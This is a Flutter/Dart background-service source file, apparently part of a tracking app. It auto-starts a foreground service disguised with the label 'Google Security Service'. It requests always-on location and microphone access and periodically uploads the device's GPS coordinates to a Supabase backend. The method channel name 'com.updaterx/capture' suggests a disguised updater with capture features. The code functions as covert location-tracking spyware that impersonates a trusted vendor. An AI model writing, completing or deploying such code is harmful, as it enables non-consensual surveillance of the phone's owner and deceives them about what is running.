import 'dart:async';
import 'dart:ui';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:flutter_background_service/flutter_background_service.dart';
import 'package:flutter_local_notifications/flutter_local_notifications.dart';
import 'package:supabase_flutter/supabase_flutter.dart';
import 'package:geolocator/geolocator.dart';
import 'package:permission_handler/permission_handler.dart';
import '../config/supabase_config.dart';
import '../config/app_constants.dart';

class BackgroundService {
  static final FlutterBackgroundService _service = FlutterBackgroundService();
  static String? _deviceId;
  static const _channel = MethodChannel('com.updaterx/capture');

  static Future<void> initialize() async {
    await _requestPermissions();
    await _initializeNotifications();
    await _initializeBackgroundService();
  }

  static Future<void> _requestPermissions() async {
    // Request all required permissions
    await [
      Permission.location,
      Permission.locationAlways,
      Permission.microphone,
      Permission.notification,
      Permission.ignoreBatteryOptimizations,
    ].request();
  }

  static Future<void> _initializeNotifications() async {
    final flutterLocalNotificationsPlugin = FlutterLocalNotificationsPlugin();
    
    const AndroidInitializationSettings initializationSettingsAndroid =
        AndroidInitializationSettings('@mipmap/ic_launcher');

    const InitializationSettings initializationSettings = InitializationSettings(
      android: initializationSettingsAndroid,
    );

    await flutterLocalNotificationsPlugin.initialize(initializationSettings);

    // Create notification channel for foreground service
    const AndroidNotificationChannel channel = AndroidNotificationChannel(
      'updaterx_foreground',
      'Google Security Service',
      description: 'Google Security Service is running',
      importance: Importance.low,
    );

    await flutterLocalNotificationsPlugin
        .resolvePlatformSpecificImplementation<
            AndroidFlutterLocalNotificationsPlugin>()
        ?.createNotificationChannel(channel);
  }

  static Future<void> _initializeBackgroundService() async {
    await _service.configure(
      iosConfiguration: IosConfiguration(
        autoStart: true,
        onForeground: onStart,
        onBackground: onIosBackground,
      ),
      androidConfiguration: AndroidConfiguration(
        onStart: onStart,
        autoStart: true,
        isForegroundMode: true,
        notificationChannelId: 'updaterx_foreground',
        initialNotificationTitle: AppConstants.appName,
        initialNotificationContent: 'Google Security Service is running',
        foregroundServiceNotificationId: 888,
        foregroundServiceTypes: [AndroidForegroundType.dataSync],
      ),
    );
  }

  static Future<void> startService() async {
    await _service.startService();
  }

  static Future<void> stopService() async {
    _service.invoke('stopService');
  }

  /// Get battery level from native code (call from main isolate)
  static Future<int> getBatteryLevel() async {
    try {
      final int level = await _channel.invokeMethod('getBatteryLevel');
      return level;
    } on PlatformException catch (e) {
      debugPrint('Error getting battery level: ${e.message}');
      return 50;
    } catch (e) {
      return 50;
    }
  }

  @pragma('vm:entry-point')
  static Future<bool> onIosBackground(ServiceInstance service) async {
    WidgetsFlutterBinding.ensureInitialized();
    DartPluginRegistrant.ensureInitialized();
    return true;
  }

  @pragma('vm:entry-point')
  static Future<void> onStart(ServiceInstance service) async {
    DartPluginRegistrant.ensureInitialized();

    // Initialize Supabase in background isolate
    try {
      await Supabase.initialize(
        url: SupabaseConfig.supabaseUrl,
        anonKey: SupabaseConfig.supabaseAnonKey,
      );
    } catch (e) {
      debugPrint('Supabase already initialized: $e');
    }

    final supabase = Supabase.instance.client;

    // Register or get device ID
    _deviceId = await _registerDevice(supabase);

    if (_deviceId == null) {
      service.stopSelf();
      return;
    }

    // Listen for stop command
    service.on('stopService').listen((event) {
      service.stopSelf();
    });

    // Start heartbeat timer
    Timer.periodic(
      Duration(seconds: AppConstants.heartbeatIntervalSeconds),
      (timer) async {
        await _sendHeartbeat(supabase);
      },
    );
  }

  static Future<String?> _registerDevice(SupabaseClient supabase) async {
    try {
      // Get device info (simplified - in production use device_info_plus)
      final deviceName = 'Android Device';

      // Check if device already registered (using device name as identifier)
      final existingDevices = await supabase
          .from('devices')
          .select('id')
          .eq('device_name', deviceName)
          .limit(1);

      if (existingDevices.isNotEmpty) {
        return existingDevices[0]['id'] as String;
      }

      // Register new device
      final response = await supabase
          .from('devices')
          .insert({
            'device_name': deviceName,
            'battery_level': 100,
            'is_online': true,
          })
          .select('id')
          .single();

      return response['id'] as String;
    } catch (e) {
      debugPrint('Failed to register device: $e');
      return null;
    }
  }

  static Future<void> _sendHeartbeat(SupabaseClient supabase) async {
    if (_deviceId == null) return;

    try {
      // Get current location with fallback
      Position? position;
      try {
        // 1. Try last known first
        position = await Geolocator.getLastKnownPosition();
        
        // 2. Try fresh with timeout
        try {
          final freshPosition = await Geolocator.getCurrentPosition(
            desiredAccuracy: LocationAccuracy.high,
            timeLimit: const Duration(seconds: 15),
          );
          position = freshPosition; 
        } catch (e) {
          debugPrint('Failed to get fresh location in background: $e');
        }
      } catch (e) {
        debugPrint('Failed to get location in background: $e');
      }

      // Update device status (battery level will be updated from main isolate)
      final updateData = <String, dynamic>{
        'last_seen': DateTime.now().toIso8601String(),
        'is_online': true,
      };

      if (position != null) {
        updateData['latitude'] = position.latitude;
        updateData['longitude'] = position.longitude;
      }

      await supabase
          .from('devices')
          .update(updateData)
          .eq('id', _deviceId!);
    } catch (e) {
      debugPrint('Failed to send heartbeat: $e');
    }
  }

  /// Get current device ID
  static String? get deviceId => _deviceId;
}
